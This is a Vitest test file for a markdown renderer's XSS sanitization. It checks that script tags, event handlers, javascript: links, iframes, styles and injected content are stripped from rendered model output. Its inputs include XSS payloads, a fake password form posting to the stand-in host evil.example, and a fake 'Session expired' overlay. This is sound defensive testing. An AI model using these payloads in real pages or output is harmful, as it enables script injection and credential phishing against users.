/* renderMarkdown is the app's single XSS boundary: the only {@html} sink
 * feeds from it, so hostile model output must be neutralized HERE. */

import { describe, expect, it } from "vitest";
import { renderMarkdown } from "./markdown";

describe("renderMarkdown sanitization", () => {
  it("strips script tags", () => {
    const html = renderMarkdown('hello <script>alert("x")</script> world');
    expect(html).not.toContain("<script");
    expect(html).not.toContain("alert(");
    expect(html).toContain("hello");
  });

  it("strips event-handler attributes", () => {
    const html = renderMarkdown('<img src="x" onerror="alert(1)">');
    expect(html).not.toContain("onerror");
    expect(html).not.toContain("alert(1)");
  });

  it("strips javascript: hrefs", () => {
    const html = renderMarkdown("[click](javascript:alert(1))");
    expect(html).not.toContain("javascript:");
  });

  it("strips iframes and inline event handlers on markdown-adjacent HTML", () => {
    const html = renderMarkdown('<iframe src="https://example.com"></iframe>\n<a href="#" onclick="x()">a</a>');
    expect(html).not.toContain("<iframe");
    expect(html).not.toContain("onclick");
  });
});

/* M1.9 (audit D6): the default DOMPurify profile let model output render a
 * working password form and a full-viewport overlay; the tightened profile
 * must strip both while benign GFM keeps rendering. */
describe("renderMarkdown tightened profile", () => {
  it("strips form-control elements (the audit's password form)", () => {
    const html = renderMarkdown(
      '<form action="https://evil.example/collect" method="post">' +
        '<input type="password" name="pw">' +
        "<select><option>role</option></select>" +
        "<textarea>notes</textarea>" +
        '<button type="submit">Sign in</button></form>',
    );
    for (const tag of ["<form", "<input", "<select", "<option", "<textarea", "<button"]) {
      expect(html).not.toContain(tag);
    }
    expect(html).not.toContain("evil.example");
  });

  it("strips the style attribute", () => {
    const html = renderMarkdown('<p style="color: red">plain</p>');
    expect(html).not.toContain("style=");
    expect(html).toContain("plain");
  });

  it("neutralizes the audit's full-viewport overlay", () => {
    const html = renderMarkdown(
      '<div style="position:fixed;inset:0;z-index:9999;background:#fff">' +
        "Session expired — sign in again</div>",
    );
    expect(html).not.toContain("position:fixed");
    expect(html).not.toContain("style=");
    // Without the styling the text is inert transcript content.
    expect(html).toContain("Session expired");
  });

  it("strips style elements (the CSS-injection twin of the style attribute)", () => {
    const html = renderMarkdown("<style>body{display:none}</style>visible");
    expect(html).not.toContain("<style");
    expect(html).not.toContain("display:none");
    expect(html).toContain("visible");
  });

  it("keeps task-list text while dropping its checkbox input", () => {
    const html = renderMarkdown("- [x] shipped\n- [ ] pending");
    expect(html).not.toContain("<input");
    expect(html).toContain("shipped");
    expect(html).toContain("pending");
  });
});

describe("renderMarkdown benign GFM", () => {
  it("renders code fences", () => {
    const html = renderMarkdown("```python\nprint('hi')\n```");
    expect(html).toContain("<pre>");
    expect(html).toContain("<code");
    expect(html).toContain("print");
  });

  it("renders tables", () => {
    const html = renderMarkdown("| a | b |\n|---|---|\n| 1 | 2 |");
    expect(html).toContain("<table>");
    expect(html).toContain("<td>1</td>");
  });

  it("renders links with safe hrefs", () => {
    const html = renderMarkdown("[docs](https://example.com/docs)");
    expect(html).toContain('href="https://example.com/docs"');
  });

  it("keeps literal HTML-looking text in code spans escaped, not executable", () => {
    const html = renderMarkdown("`<script>` is an HTML tag");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toContain("<script>");
  });
});
